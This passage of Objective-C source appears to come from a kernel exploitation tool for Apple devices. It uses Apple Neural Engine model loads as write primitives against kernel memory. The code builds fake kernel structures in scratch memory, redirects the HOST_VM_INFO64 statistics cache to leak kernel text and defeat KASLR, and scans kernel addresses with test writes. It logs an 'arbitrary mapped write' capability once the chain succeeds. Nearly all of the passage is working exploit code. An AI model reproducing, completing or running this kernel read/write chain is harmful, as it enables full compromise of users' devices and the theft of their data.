        bootstrapValueArgument.length == 0) {
        self.ready = NO;
        return [self fail:@"prime-only read is restricted to the bootstrap count probe"
                         code:96 error:error];
    }
    if (zeroOnly || maxOnly) {
        uint64_t target = scratch + kExactFakeContextOffset + 0xa0;
        if (![self zero64AtAddress:target error:error]) {
            self.ready = NO;
            return NO;
        }
        if (maxOnly) {
            uint64_t value = target + 0x60;
            if (![self write64MaxAtAddress:target value:value error:error]) {
                self.ready = NO;
                return NO;
            }
            [self emit:[NSString stringWithFormat:
                @"H18_MAX_ONLY PASS target=%@ value=%@ planes=%u/%u",
                Hex64(target), Hex64(value), _profile->writeLowPlane,
                _profile->writeHighPlane]];
            self.ready = NO;
            return [self fail:@"H18 max carrier passed; stopped before write setup"
                             code:91 error:error];
        }
        [self emit:[NSString stringWithFormat:
            @"H18_ZERO_ONLY PASS target=%@ transport=bounded-post-store-reject",
            Hex64(target)]];
        self.ready = NO;
        return [self fail:@"H18 zero carrier passed; stopped before write setup"
                         code:90 error:error];
    }
    if (relayRearmOnly) {
        uint64_t control = 0;
        kern_return_t hostReturn = KERN_FAILURE;
        mach_msg_type_number_t hostCount = 0;
        BOOL addressOK = !__builtin_add_overflow(
            _profile->hostVMInfo64ControlBase, slide, &control);
        BOOL currentReset = addressOK &&
            [self zero64AtAddress:control + 8 error:error];
        BOOL lastReset = currentReset &&
            [self zero64AtAddress:control error:error];
        NSData *refreshed = lastReset ?
            HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
        [self emit:[NSString stringWithFormat:
            @"RELAY_REARM current=%d last=%d refreshed=%d kr=0x%x count=%u",
            currentReset, lastReset, refreshed != nil, hostReturn, hostCount]];
        self.ready = NO;
        if (!refreshed) {
            return [self fail:@"HOST_VM_INFO64 relay rearm failed"
                             code:95 error:error];
        }
        return [self fail:@"HOST_VM_INFO64 relay rearmed; stopped before write setup"
                         code:95 error:error];
    }
    if ([arguments containsObject:@"--hoststats-read-probe"]) {
        // Freeze the HOST_VM_INFO64 cache and repoint its backing-store
        // pointer at known kernel text.  The frozen copyout then returns
        // those bytes to user space, which verifies the max-carrier write
        // and gives a bounded kernel read without the ANE read carrier.
        uint64_t control = 0;
        uint64_t restorePtr = 0;
        const BOOL addressOK =
            !__builtin_add_overflow(_profile->hostVMInfo64ControlBase,
                                    slide, &control) &&
            !__builtin_add_overflow(_profile->hostVMInfo64DataBase,
                                    slide, &restorePtr);
        const uint64_t headerTarget = self.runtimeKernelBase;
        const uint64_t textTarget = self.runtimeKernelBase +
            (_profile->textExecBase - _profile->staticKernelBase) + 0x400;
        kern_return_t probeReturn = KERN_FAILURE;
        mach_msg_type_number_t probeCount = 0;
        BOOL frozen = addressOK &&
            [self write64MaxAtAddress:control value:UINT64_MAX error:error] &&
            [self write64MaxAtAddress:control + 8 value:0x100 error:error];
        NSData *frozenA = frozen ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        usleep(1600 * 1000);
        NSData *frozenB = frozen ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        NSUInteger frozenDiffs = 0;
        if (frozenA.length == frozenB.length && frozenA.length != 0) {
            for (NSUInteger offset = 0;
                 offset + sizeof(uint64_t) <= frozenB.length; offset += 8) {
                if (Read64(frozenA, offset) != Read64(frozenB, offset)) {
                    ++frozenDiffs;
                }
            }
        } else {
            frozenDiffs = NSUIntegerMax;
        }
        BOOL headerSet = frozen &&
            [self write64MaxAtAddress:control + 0x18 value:headerTarget
                                 error:error];
        NSData *header = headerSet ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        uint64_t headerQ0 = header.length >= 8 ? Read64(header, 0) : ~0ULL;
        BOOL textSet = headerSet &&
            [self write64MaxAtAddress:control + 0x18 value:textTarget
                                 error:error];
        NSData *text = textSet ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        uint64_t textQ0 = text.length >= 8 ? Read64(text, 0) : ~0ULL;
        BOOL restored = headerSet &&
            [self write64MaxAtAddress:control + 0x18 value:restorePtr
                                 error:error];
        NSError *ignored = nil;
        [self zero64AtAddress:control + 8 error:&ignored];
        [self zero64AtAddress:control error:&ignored];
        usleep(1250 * 1000);
        NSData *refresh = HostVMInfo64Copy(1, &probeReturn, &probeCount);
        uint64_t refreshQ0 = refresh.length >= 8 ? Read64(refresh, 0) : ~0ULL;
        NSString *probeLine = [NSString stringWithFormat:
            @"HOSTSTATS_READ_PROBE control=%@ frozen=%d frozen_diffs=%lu header=%@ expected=0x100000cfeedfacf text=%@ expected_text=0x5280000fcb0901cd restored=%d refresh_q0=%@ kr=0x%x",
            Hex64(control), frozen, (unsigned long)frozenDiffs,
            Hex64(headerQ0), Hex64(textQ0), restored, Hex64(refreshQ0),
            probeReturn];
        [self emit:probeLine];
        DurableWriteData([self relayArtifactURL:@"hoststats-read-probe.txt"],
                         [probeLine dataUsingEncoding:NSUTF8StringEncoding]);
        self.ready = NO;
        return [self fail:@"hoststats read probe complete" code:96
                    error:error];
    }
    if ([arguments containsObject:@"--relay-db-probe"]) {
        // Positive control for the pinned HOST_VM_INFO64 cache backing store.
        // Freeze the cache with the validated max carrier, overwrite one
        // result-lane qword through the same carrier, and read the copyout
        // back before restoring the original value and rearming the cache.
        uint64_t control = 0;
        uint64_t relay = 0;
        const BOOL addressOK =
            !__builtin_add_overflow(_profile->hostVMInfo64ControlBase,
                                    slide, &control) &&
            !__builtin_add_overflow(_profile->hostVMInfo64DataBase,
                                    slide, &relay);
        kern_return_t probeReturn = KERN_FAILURE;
        mach_msg_type_number_t probeCount = 0;
        uint64_t original = 0;
        uint64_t refreshed = ~0ULL;
        BOOL frozen = addressOK &&
            [self write64MaxAtAddress:control value:UINT64_MAX error:error] &&
            [self write64MaxAtAddress:control + 8 value:0x100 error:error];
        NSData *baseline = frozen ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        NSData *confirm = frozen ?
            HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
        NSUInteger stableDiffs = 0;
        if (baseline.length == confirm.length) {
            for (NSUInteger offset = 0;
                 offset + sizeof(uint64_t) <= baseline.length; offset += 8) {
                if (Read64(baseline, offset) != Read64(confirm, offset)) {
                    ++stableDiffs;
                }
            }
        } else {
            stableDiffs = NSUIntegerMax;
        }
        if (baseline && baseline.length >= 0x50) {
            original = Read64(baseline, 0x48);
        }
        // The chained fixup low bits match a base-0x700c000 decode, but the
        // frozen copyout does not observe a store there. Scan the nearby
        // base-convention deltas with a zero-valued max store; a landed
        // store shows up as a zeroed qword in the frozen copyout.
        const int64_t deltas[] = {0, -0x8000, 0x8000, -0x4000, 0x4000,
                                  -0x10000, 0x10000, -0x18000, 0x18000,
                                  -0x20000, 0x20000};
        NSMutableString *scan = [NSMutableString string];
        uint64_t hitAddress = 0;
        NSUInteger hitDiffs = 0;
        for (NSUInteger index = 0;
             frozen && index < sizeof(deltas) / sizeof(deltas[0]); ++index) {
            uint64_t candidate = (uint64_t)((int64_t)relay + deltas[index]);
            if (!IsCanonicalKernelAddress(candidate) ||
                !IsCanonicalKernelAddress(candidate + 0x57)) {
                continue;
            }
            NSData *pre = HostVMInfo64Copy(1, &probeReturn, &probeCount);
            NSError *oneError = nil;
            BOOL wrote = pre.length >= 0x50 &&
                [self write64MaxAtAddress:candidate + 0x48
                                     value:0 error:&oneError];
            NSData *post = wrote ?
                HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
            NSUInteger diffs = 0;
            if (pre.length == post.length) {
                for (NSUInteger offset = 0;
                     offset + sizeof(uint64_t) <= post.length; offset += 8) {
                    if (Read64(pre, offset) != Read64(post, offset)) ++diffs;
                }
            } else {
                diffs = NSUIntegerMax;
            }
            uint64_t landed = (post.length >= 0x50) ?
                Read64(post, 0x48) : ~0ULL;
            [scan appendFormat:@"%+lld=%@/d%lu ", (long long)deltas[index],
                Hex64(landed), (unsigned long)diffs];
            if (wrote && (diffs != 0 || landed == 0)) {
                hitAddress = candidate;
                hitDiffs = diffs;
                break;
            }
        }
        if (hitAddress != 0) {
            // Put the observed value back through the composed writer.
            [self bootstrapWrite64AtAddress:hitAddress + 0x48
                                      value:original error:error];
        }
        BOOL written = hitAddress != 0;
        NSUInteger landingDiffs = hitDiffs;
        NSError *ignored = nil;
        [self zero64AtAddress:control + 8 error:&ignored];
        [self zero64AtAddress:control error:&ignored];
        usleep(1250 * 1000);
        NSData *refresh = HostVMInfo64Copy(1, &probeReturn, &probeCount);
        if (refresh && refresh.length >= 0x50) {
            refreshed = Read64(refresh, 0x48);
        }
        NSString *probeLine = [NSString stringWithFormat:
            @"RELAY_DB_PROBE control=%@ relay=%@ frozen=%d stable_diffs=%lu original=%@ hit=%@ written=%d landing_diffs=%lu scan=[%@] refreshed=%@ kr=0x%x",
            Hex64(control), Hex64(relay), frozen,
            (unsigned long)stableDiffs, Hex64(original), Hex64(hitAddress),
            written, (unsigned long)landingDiffs, scan, Hex64(refreshed),
            probeReturn];
        [self emit:probeLine];
        DurableWriteData([self relayArtifactURL:@"relay-db-probe.txt"],
                         [probeLine dataUsingEncoding:NSUTF8StringEncoding]);
        self.ready = NO;
        return [self fail:@"relay database probe complete" code:96
                    error:error];
    }
    if ([arguments containsObject:@"--zero-relay-probe"]) {
        // Observe the native H12 zero carrier without any max-carrier write.
        // Warm the clone/compile path, keep the host_statistics64 cache warm,
        // and store at several offsets inside its kernel buffer.  Diffing the
        // whole copyout after each load shows a landed store even when the
        // driver's address bias differs from the validated 24B156 layout.
        uint64_t relay = 0;
        const BOOL addressOK = !__builtin_add_overflow(
            _profile->hostVMInfo64DataBase, slide, &relay);
        NSError *warmError = nil;
        BOOL warmed = addressOK &&
            [self zero64AtAddress:scratch + kExactFakeContextOffset + 0xa0
                            error:&warmError];
        [self emit:[NSString stringWithFormat:
            @"ZERO_RELAY_WARM scratch_zero=%d error=%@",
            warmed, warmError.localizedDescription ?: @"none"]];
        kern_return_t probeReturn = KERN_FAILURE;
        mach_msg_type_number_t probeCount = 0;
        NSData *prime = addressOK ?
            HostVMInfo64Copy(kHostVMInfo64PrimeCalls, &probeReturn,
                             &probeCount) : nil;
        [self emit:[NSString stringWithFormat:
            @"ZERO_RELAY_PLAN relay=%@ prime=%lu",
            Hex64(relay), (unsigned long)prime.length]];
        gKRWZeroRelayKeepalive = 1;
        dispatch_group_t keepalive = dispatch_group_create();
        dispatch_group_async(keepalive,
                             dispatch_get_global_queue(
                                 QOS_CLASS_USER_INITIATED, 0), ^{
            TerminusHostVMInfo64Data stats;
            while (gKRWZeroRelayKeepalive) {
                memset(&stats, 0, sizeof(stats));
                mach_msg_type_number_t count = kTerminusHostVMInfo64Count;
                host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&stats, &count);
                usleep(40 * 1000);
            }
        });
        const NSUInteger offsets[] = {0x40, 0x60, 0x80, 0xa0, 0xc0, 0x100};
        for (NSUInteger index = 0;
             index < sizeof(offsets) / sizeof(offsets[0]); ++index) {
            NSUInteger target = offsets[index];
            NSError *oneError = nil;
            BOOL issued = [self zero64AtAddress:relay + target
                                          error:&oneError];
            NSData *after = issued ?
                HostVMInfo64Copy(1, &probeReturn, &probeCount) : nil;
            NSUInteger changed = 0;
            NSUInteger firstChange = 0;
            uint64_t firstBefore = 0;
            uint64_t firstAfter = 0;
            if (prime.length == after.length) {
                for (NSUInteger offset = 0;
                     offset + sizeof(uint64_t) <= after.length; offset += 8) {
                    uint64_t before = Read64(prime, offset);
                    uint64_t now = Read64(after, offset);
                    if (before == now) continue;
                    if (changed == 0) {
                        firstChange = offset;
                        firstBefore = before;
                        firstAfter = now;
                    }
                    ++changed;
                }
            }
            [self emit:[NSString stringWithFormat:
                @"ZERO_RELAY_STEP target=%lu issued=%d changed=%lu first=%lu:%@->%@ error=%@",
                (unsigned long)target, issued, (unsigned long)changed,
                (unsigned long)firstChange, Hex64(firstBefore),
                Hex64(firstAfter), oneError.localizedDescription ?: @"none"]];
        }
        gKRWZeroRelayKeepalive = 0;
        dispatch_group_wait(keepalive, DISPATCH_TIME_FOREVER);
        self.ready = NO;
        return [self fail:@"zero relay probe complete" code:96 error:error];
    }
    if (bootstrapCountProbe) {
        const uint64_t countAddress =
            scratch + kExactFakeProcedureOffset + 0xa0;
        uint64_t observed = 0;
        _bootstrapRestoreOnly = YES;
        if (![self bootstrapWrite64AtAddress:countAddress value:1 error:error] ||
            ![self bootstrapRead64AtAddress:countAddress
                                      value:&observed
                                      error:error]) {
            _bootstrapRestoreOnly = NO;
            self.ready = NO;
            return NO;
        }
        BOOL cleaned =
            [self bootstrapWrite64AtAddress:countAddress value:0 error:error];
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"BOOTSTRAP_COUNT_PROBE observed=%@ expected=%@ cleaned=%d",
            Hex64(observed), Hex64(1), cleaned]];
        self.ready = NO;
        if (!cleaned || observed != 1) {
            return [self fail:@"bootstrap count write/readback mismatch"
                             code:94 error:error];
        }
        return [self fail:@"bootstrap count write/readback passed; stopped before exact carrier"
                         code:94 error:error];
    }
    if (bootstrapValueArgument.length != 0) {
        uint64_t requested = 0;
        if (!ParseUInt64(bootstrapValueArgument, &requested)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value probe argument"
                             code:97 error:error];
        }
        uint64_t valueSlots = 1;
        if (bootstrapValueSlotsArgument.length != 0 &&
            (!ParseUInt64(bootstrapValueSlotsArgument, &valueSlots) ||
             valueSlots == 0 || valueSlots > 7)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value slot mask"
                             code:97 error:error];
        }
        uint64_t targetOffset = kExactFakeProcedureOffset + 0xa0;
        if (bootstrapValueOffsetArgument.length != 0 &&
            (!ParseUInt64(bootstrapValueOffsetArgument, &targetOffset) ||
             (targetOffset & 7) != 0 || targetOffset < 0x40 ||
             targetOffset > _profile->scratchSize - 0x30)) {
            self.ready = NO;
            return [self fail:@"invalid bootstrap value target offset"
                             code:97 error:error];
        }
        uint64_t target = 0;
        if (__builtin_add_overflow(scratch, targetOffset, &target)) {
            self.ready = NO;
            return [self fail:@"bootstrap value target overflow"
                             code:97 error:error];
        }
        uint64_t observed = 0;
        _bootstrapRestoreOnly = YES;
        _maxWriteValueSlotMask = (NSUInteger)valueSlots;
        BOOL issued = [self bootstrapWrite64AtAddress:target
                                                value:requested
                                                error:error];
        _maxWriteValueSlotMask = 1;
        BOOL read = issued &&
            [self bootstrapRead64AtAddress:target
                                     value:&observed
                                     error:error];
        BOOL cleaned = read &&
            [self bootstrapWrite64AtAddress:target value:0 error:error];
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"BOOTSTRAP_VALUE_PROBE requested=%@ observed=%@ slots=0x%llx offset=0x%llx issued=%d read=%d cleaned=%d",
            Hex64(requested), Hex64(observed), valueSlots, targetOffset,
            issued, read, cleaned]];
        self.ready = NO;
        if (!issued || !read || !cleaned || observed != requested) {
            return [self fail:@"bootstrap value write/readback mismatch"
                             code:97 error:error];
        }
        return [self fail:@"bootstrap value write/readback passed; stopped before exact carrier"
                         code:97 error:error];
    }
    if (diagnosticReadArgument.length != 0) {
        uint64_t address = 0;
        BOOL parsed = ParseUInt64(diagnosticReadArgument, &address) &&
            IsCanonicalKernelAddress(address) && !(address & 7);
        uint64_t observed = 0;
        NSError *probeError = nil;
        _bootstrapRestoreOnly = YES;
        _diagnosticReadPoison = parsed;
        BOOL readBack = parsed &&
            [self bootstrapRead64AtAddress:address
                                     value:&observed
                                     error:&probeError];
        _diagnosticReadPoison = NO;
        _bootstrapRestoreOnly = NO;
        const uint64_t poison = 0xfeedfacedeadbeefULL;
        BOOL carrierChanged = readBack && observed != poison;
        [self emit:[NSString stringWithFormat:
            @"DIAGNOSTIC_READ64 address=%@ observed=%@ parsed=%d poisoned=1 carrier_changed=%d readback=%d error=%@",
            Hex64(address), Hex64(observed), parsed, carrierChanged, readBack,
            probeError.localizedDescription ?: @"none"]];
        self.ready = NO;
        return [self fail:@"single diagnostic read complete"
                         code:98 error:error];
    }
    if (exactAccumulatorReadOnly) {
        const uint64_t procedure = scratch + kExactFakeProcedureOffset;
        const uint64_t context = scratch + kExactFakeContextOffset;
        const uint64_t addresses[] = {
            context + 0xa8, context + 0xb0,
            scratch + kExactStateVectorOffset +
                kExactStateCount * sizeof(uint64_t),
            context + 0xa0,
            procedure + 0x98, procedure + 0xb8,
            procedure + 0x148, procedure + 0x150,
            procedure + 0x160, procedure + 0x168,
            procedure + 0x1f0,
        };
        const char *names[] = {
            "context-state-current", "context-state-end",
            "context-appended-state", "context-state-begin",
            "subtype5-count", "post-parse-sentinel",
            "subtype5-vector-begin",
            "subtype5-vector-end", "bind-vector-begin",
            "bind-vector-end", "accumulator",
        };
        uint64_t observed[sizeof(addresses) / sizeof(addresses[0])] = {0};
        NSError *probeError = nil;
        _bootstrapRestoreOnly = YES;
        BOOL readBack = YES;
        for (NSUInteger i = 0;
             i < sizeof(addresses) / sizeof(addresses[0]); ++i) {
            BOOL oneRead = [self bootstrapRead64AtAddress:addresses[i]
                                                    value:&observed[i]
                                                    error:&probeError];
            [self emit:[NSString stringWithFormat:
                @"H18_EXACT_STATE_READ_ONLY field=%s address=%@ observed=%@ readback=%d error=%@",
                names[i], Hex64(addresses[i]), Hex64(observed[i]),
                oneRead, probeError.localizedDescription ?: @"none"]];
            if (!oneRead) {
                readBack = NO;
                break;
            }
        }
        const uint64_t vectorBegin = observed[6];
        const uint64_t vectorEnd = observed[7];
        if (readBack && IsCanonicalKernelAddress(vectorBegin) &&
            IsCanonicalKernelAddress(vectorEnd) && vectorEnd >= vectorBegin &&
            (vectorEnd - vectorBegin) / sizeof(uint64_t) <= 4 &&
            !(vectorBegin & (sizeof(uint64_t) - 1)) &&
            !(vectorEnd & (sizeof(uint64_t) - 1))) {
            const NSUInteger objectCount =
                (NSUInteger)((vectorEnd - vectorBegin) / sizeof(uint64_t));
            for (NSUInteger i = 0; i < objectCount; ++i) {
                uint64_t object = 0;
                BOOL pointerRead = [self bootstrapRead64AtAddress:
                    vectorBegin + i * sizeof(uint64_t)
                                                      value:&object
                                                      error:&probeError];
                [self emit:[NSString stringWithFormat:
                    @"H18_EXACT_OBJECT_POINTER index=%lu slot=%@ object=%@ readback=%d error=%@",
                    (unsigned long)i,
                    Hex64(vectorBegin + i * sizeof(uint64_t)), Hex64(object),
                    pointerRead, probeError.localizedDescription ?: @"none"]];
                if (!pointerRead || !IsCanonicalKernelAddress(object)) {
                    readBack = NO;
                    break;
                }
                const uint64_t objectOffsets[] = {
                    0x00, 0x08, 0x28, 0x40, 0x48, 0x50, 0x58, 0x60, 0x68,
                };
                for (NSUInteger j = 0;
                     j < sizeof(objectOffsets) / sizeof(objectOffsets[0]);
                     ++j) {
                    uint64_t field = 0;
                    BOOL fieldRead = [self bootstrapRead64AtAddress:
                        object + objectOffsets[j]
                                                          value:&field
                                                          error:&probeError];
                    [self emit:[NSString stringWithFormat:
                        @"H18_EXACT_OBJECT_FIELD index=%lu object=%@ offset=0x%02llx observed=%@ readback=%d error=%@",
                        (unsigned long)i, Hex64(object), objectOffsets[j],
                        Hex64(field), fieldRead,
                        probeError.localizedDescription ?: @"none"]];
                    if (!fieldRead) {
                        readBack = NO;
                        break;
                    }
                }
                if (!readBack) break;
            }
        }
        _bootstrapRestoreOnly = NO;
        [self emit:[NSString stringWithFormat:
            @"H18_EXACT_ACCUMULATOR_READ_ONLY address=%@ observed=%@ readback=%d error=%@",
            Hex64(procedure + 0x1f0), Hex64(observed[10]), readBack,
            probeError.localizedDescription ?: @"none"]];
        self.ready = NO;
        return [self fail:@"H18 exact accumulator read-only probe complete"
                         code:97 error:error];
    }
    const BOOL isH12 = UsesH12NativeReadCarrier(_profile);
    const BOOL usesComposedExact = UsesComposedExactWrite(_profile);
    const BOOL writeCapable =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) != 0;
    if (!writeCapable) {
        _exactScratchReady = NO;
        _exactDescriptorVectorNeedsRepair = NO;
        [self emit:@"EXACT_SCRATCH SKIP route=profile-read-only"];
    } else if (usesComposedExact && !isH12) {
        // H18 uses its device-validated zero carrier plus the proven max
        // carrier. H12 also keeps that route for nonzero values, but prepares
        // the bounded direct graph below so requested zeroes have an exact
        // final store rather than the native zero graph's parser residue.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = NO;
        [self emit:[NSString stringWithFormat:
            @"EXACT_SCRATCH SKIP route=%@ transient_target_zero=1",
            ComposedExactWriteRoute(_profile)]];
    } else if (resumeExactScratch) {
        // Diagnostic-only continuation for the same validated boot.  A prior
        // exact-only attempt populated the pinned scratch graph but exhausted
        // aned's retained-program budget while writing the final controls.
        _exactScratchReady = YES;
        _exactDescriptorVectorNeedsRepair = YES;
        [self emit:[NSString stringWithFormat:
            @"EXACT_SCRATCH RESUME context=%@ boot_local=1",
            Hex64(scratch + kExactFakeContextOffset)]];
    } else {
        _exactScratchFieldLimit = partialChunkLimit;
        _exactScratchChunkIncomplete = NO;
        _exactScratchNextIndex = 0;
        if (partialResumeIndex != 0) {
            [self emit:[NSString stringWithFormat:
                @"EXACT_SCRATCH PARTIAL_RESUME context=%@ start=%lu boot_local=1",
                Hex64(scratch + kExactFakeContextOffset),
                (unsigned long)partialResumeIndex]];
        }
        // The stable socket path needs this 82-field graph before its first
        // read. Sync the ordered trace and ANE journal every eight fields
        // inside the builder, then again when it finishes or fails.
        BOOL batchScratch = [self supportsStableSocketCarrier] &&
            !exactOnly && partialResumeIndex == 0 &&
            partialChunkLimit == 0;
        if (batchScratch) {
            _bootstrapBufferedLogging = YES;
            [_transport beginBatchedJournal];
        }
        BOOL scratchPrepared = NO;
        @try {
            scratchPrepared = [self prepareExactWriteScratchFromIndex:
                partialResumeIndex error:error];
        } @finally {
            if (batchScratch) {
                [_transport endBatchedJournal];
                if (_bootstrapBufferedLogging) {
                    _bootstrapBufferedLogging = NO;
                    [self flushTranscriptDurably];
                }
            }
        }
        if (!scratchPrepared) {
            self.ready = NO;
            return NO;
        }
        if (_exactScratchChunkIncomplete) {
            self.ready = NO;
            return [self fail:[NSString stringWithFormat:
                @"exact scratch chunk complete; relaunch from %lu",
                (unsigned long)_exactScratchNextIndex]
                             code:93 error:error];
        }
    }
    if (exactOnly) {
        uint64_t target = scratch + kKernelDataProofOffset;
        uint64_t value = 0x4141414141414141ULL;
        BOOL accumulatorOneProbe =
            [arguments containsObject:@"--exact-accumulator-one-probe"];
        if (![self write64ExactAtAddress:target value:value error:error]) {
            self.ready = NO;
            return NO;
        }
        if (_allowCompletedExactLoad) {
            uint64_t observed = 0;
            uint64_t accumulator = 0;
            NSError *verifyError = nil;
            _bootstrapRestoreOnly = YES;
            // A completed H18 program can leave HOST_VM_INFO64's result lanes
            // equal to an earlier kernel pointer.  Poison both lanes before
            // each verification read so an unchanged cache cannot masquerade
            // as the accumulator or target value.
            _diagnosticReadPoison = YES;
            // Prove the requested store first.  The auxiliary accumulator is
            // diagnostic state and must not short-circuit target readback.
            BOOL readBack = [self bootstrapRead64AtAddress:target
                                                      value:&observed
                                                      error:&verifyError];
            BOOL accumulatorRead = YES;
            if (!usesComposedExact) {
                accumulatorRead = [self bootstrapRead64AtAddress:
                    scratch + kExactFakeProcedureOffset + 0x1f0
                                                            value:&accumulator
                                                            error:&verifyError];
            }
            _diagnosticReadPoison = NO;
            BOOL cleaned = [self bootstrapWrite64AtAddress:target
                                                     value:0
                                                     error:&verifyError];
            BOOL accumulatorCleaned = !accumulatorOneProbe ||
                [self bootstrapWrite64AtAddress:
                    scratch + kExactFakeProcedureOffset + 0x1f0
                                           value:0
                                           error:&verifyError];
            _bootstrapRestoreOnly = NO;
            [self emit:[NSString stringWithFormat:
                @"H18_EXACT_LOADED_PROBE route=%@ accumulator=%@ accumulator_read=%d observed=%@ expected=%@ readback=%d cleaned=%d accumulator_one_probe=%d accumulator_cleaned=%d",
                usesComposedExact ? ComposedExactWriteRoute(_profile) :
                    @"direct_exact",
                Hex64(accumulator), accumulatorRead, Hex64(observed),
                Hex64(value), readBack, cleaned, accumulatorOneProbe,
                accumulatorCleaned]];
            BOOL accumulatorMatches = usesComposedExact ||
                (accumulatorRead && accumulator == value);
            if (!accumulatorMatches || !readBack ||
                observed != value || !cleaned || !accumulatorCleaned) {
                self.ready = NO;
                return [self fail:[NSString stringWithFormat:
                    @"H18 completed-load exact probe mismatch: %@",
                    verifyError.localizedDescription ?: @"readback mismatch"]
                                 code:92 error:error];
            }
        }
        [self emit:[NSString stringWithFormat:
            @"H18_EXACT_ONLY PASS target=%@ value=%@",
            Hex64(target), Hex64(value)]];
        self.ready = NO;
        return [self fail:@"H18 exact carrier passed; stopped before read setup"
                         code:92 error:error];
    }
    NSString *writeStatus =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) ?
        @"ready" : @"unsealed";
    [self emit:[NSString stringWithFormat:
        @"KASLR PASS slide=%@ base=%@ scratch=%@ qos=%u exact_store=%@ fixed_copyout_relay=ready",
        Hex64(slide), Hex64(base), Hex64(scratch), _transport.qos,
        writeStatus]];
    return YES;
}

#pragma mark - Write primitives

- (BOOL)validateAlignedWriteAddress:(uint64_t)address
                              error:(NSError **)error {
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) || (address & 7)) {
        return [self fail:[NSString stringWithFormat:
            @"write address is not canonical/aligned: %@", Hex64(address)]
                         code:21 error:error];
    }
    return YES;
}

- (BOOL)validateMaxWriteAddress:(uint64_t)address error:(NSError **)error {
    uint64_t last = 0;
    if (!self.ready) return [self fail:@"krw not initialized" code:20 error:error];
    if (!IsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, 7ULL, &last) ||
        !IsCanonicalKernelAddress(last)) {
        return [self fail:[NSString stringWithFormat:
            @"max-write address is not a canonical eight-byte window: %@",
            Hex64(address)] code:21 error:error];
    }
    return YES;
}

- (BOOL)acceptsCompletedModelLoad:(KRWModelLoadResult *)result {
    return ProfileAcceptsCompletedModelLoad(_profile) && result &&
        !result.exceptionRaised && result.loaded &&
        result.programHandle != 0 && !result.loadError;
}

- (BOOL)expectedFailResult:(KRWModelLoadResult *)result
                        op:(NSString *)op
                     error:(NSError **)error {
    NSNumber *underlying = [result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[@"_ANEErrorLoadStage"]
        isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL expected = result && !result.exceptionRaised && !result.loaded &&
        result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:@"com.apple.appleneuralengine"] &&
        (result.loadError.code == 53 || result.loadError.code == 59) &&
        underlying.unsignedIntValue == 1 && stage.unsignedIntValue == 4;
    if (expected) return YES;
    if ([self acceptsCompletedModelLoad:result]) return YES;
    return [self fail:[NSString stringWithFormat:
        @"%@ did not reach the pinned post-store failure: loaded=%d handle=%llu error=%@",
        op, result.loaded, result.programHandle,
        result.errorChain ?: @"missing-result"] code:22 error:error];
}

- (BOOL)prepareZeroRedirectScratchWithError:(NSError **)error {
    if (_profile->zeroMapCount != 2 || _zeroRedirectScratchReady) return YES;

    uint64_t procedure = 0;
    uint64_t vector = 0;
    uint64_t descriptor = 0;
    uint64_t scratchEnd = 0;
    if (__builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectProcedureOffset, &procedure) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectVectorOffset, &vector) ||
        __builtin_add_overflow(self.scratchAddress,
                               kZeroRedirectDescriptorOffset, &descriptor) ||
        __builtin_add_overflow(self.scratchAddress, _profile->scratchSize,
                               &scratchEnd) ||
        procedure + 0x110 > vector || vector + 8 > descriptor ||
        descriptor + 0x78 > scratchEnd ||
        descriptor + 0x78 > self.scratchAddress + 0x2710ULL) {
        return [self fail:@"zero redirect exceeds pinned H18 scratch"
                         code:23 error:error];
    }

    typedef struct {
        uint64_t address;
        uint64_t value;
    } ZeroRedirectWrite;
    const ZeroRedirectWrite writes[] = {
        // populateAllIOBinds first snapshots and sorts the bind range at
        // +0xd0/+0xd8/+0xe0.  The redirected object lives in persistent
        // scratch rather than a freshly zeroed allocation, so publish an
        // explicit empty range before the driver sees it.  Without this,
        // 24A94425 followed a stale entry equal to `procedure`, then faulted
        // at descriptor->name (+0x68).
        {procedure + 0xd0, vector},
        {procedure + 0xd8, vector},
        {procedure + 0xe0, vector},
        {procedure + 0x100, vector},
        {procedure + 0x108, vector + sizeof(uint64_t)},
        {procedure + 0x110, vector + sizeof(uint64_t)},
        {vector, descriptor},
        // descriptor+0x32 is the 16-bit resource kind.  Type 10 maps to
        // helper selector zero, which returns without storing through x4.
        {descriptor + 0x30, 10ULL << 16},
    };
    const NSUInteger savedValueSlotMask = _maxWriteValueSlotMask;
    _maxWriteValueSlotMask = 1;
    BOOL prepared = YES;
    for (NSUInteger i = 0;
         i < sizeof(writes) / sizeof(writes[0]); ++i) {
        if (![self write64MaxAtAddress:writes[i].address
                                 value:writes[i].value
                                 error:error]) {
            prepared = NO;
            break;
        }
    }
    _maxWriteValueSlotMask = savedValueSlotMask;
    if (!prepared) return NO;

    _zeroRedirectScratchReady = YES;
    [self emit:[NSString stringWithFormat:
        @"H18_ZERO_REDIRECT READY procedure=%@ vector=%@ descriptor=%@",
        Hex64(procedure), Hex64(vector), Hex64(descriptor)]];
    return YES;
}

- (BOOL)zero64AtAddress:(uint64_t)address error:(NSError **)error {
    return [self zero64AtAddress:address loadResult:NULL error:error];
}

